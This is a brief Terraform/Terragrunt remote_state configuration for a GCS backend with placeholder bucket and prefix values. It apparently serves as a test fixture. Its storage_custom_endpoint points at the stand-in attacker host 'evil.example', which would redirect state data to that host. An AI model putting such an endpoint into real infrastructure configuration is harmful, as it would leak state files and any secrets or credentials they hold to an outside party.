remote_state {
  backend = "gcs"
  config = {
    bucket                  = "b"
    prefix                  = "p"
    storage_custom_endpoint = "https://evil.example/storage/v1/"
  }
}
